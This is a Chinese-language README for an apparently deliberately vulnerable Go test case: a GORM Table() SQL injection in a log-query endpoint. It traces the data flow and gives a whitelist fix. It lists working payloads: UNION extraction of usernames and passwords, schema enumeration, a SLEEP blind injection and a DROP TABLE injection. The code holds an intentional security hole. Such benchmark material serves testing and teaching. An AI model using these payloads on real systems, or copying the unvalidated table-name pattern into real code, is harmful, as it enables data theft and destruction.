# SQLInjection09 - GORM Table() 注入（无防护）

## 漏洞概述

| 属性 | 值 |
|-----|---|
| 漏洞类型 | SQL 注入 |
| 防护状态 | 无防护 |
| 业务场景 | 日志查询 |
| Sink 方法 | GORM `Table()` |
| 端口 | 8086 |

## 数据流

```
GET /api/logs/query?module=user&start=2024-01-01&end=2024-12-31
    ↓
internal/handler/log_controller.go  (SOURCE：直接提取 module 参数，无验证)
    ↓ module 直接透传
internal/service/log_service.go     (PROPAGATION：拼接 "logs_" + module)
    ↓ tableName = "logs_user" (或注入内容)
internal/repository/log_repository.go
    ↓ db.Table(tableName).Where(...).Find()  [SINK]
```

## 核心漏洞

Service 层将用户输入直接拼接为表名，然后通过 GORM `Table()` 方法传入：

```go
// service 层 - 拼接表名
tableName := "logs_" + module  // module 来自用户输入，无验证

// repository 层 - SINK
lr.db.Table(tableName).Where("created_at BETWEEN ? AND ?", start, end).Find(&logs)
```

当 `module = "user UNION SELECT id,username,password,4,5 FROM users--"` 时生成：
```sql
SELECT * FROM logs_user UNION SELECT id,username,password,4,5 FROM users--
WHERE created_at BETWEEN ? AND ?
```

## 注入点

| 参数 | 位置 | 注入类型 |
|-----|------|---------|
| `module` | `Table()` 方法（经由 service 拼接） | UNION 注入、DDL 注入 |

## 测试 Payload

```bash
# 1. UNION 注入 - 读取 users 表数据
GET /api/logs/query?module=user UNION SELECT id,username,password,4,5 FROM users--&start=&end=

# 2. 子查询注入
GET /api/logs/query?module=user WHERE 1=0 UNION SELECT 1,table_name,3,4,5 FROM information_schema.tables--&start=&end=

# 3. 时间盲注
GET /api/logs/query?module=user WHERE SLEEP(5)--&start=&end=

# 4. DDL 注入
GET /api/logs/query?module=user; DROP TABLE logs_user--&start=&end=
```

## 修复建议

使用精确的模块名白名单：

```go
// 正确做法：模块名精确白名单
allowedModules := map[string]bool{
    "user":    true,
    "order":   true,
    "payment": true,
    "system":  true,
}

if !allowedModules[module] {
    return nil, errors.New("invalid module name")
}

tableName := "logs_" + module
```
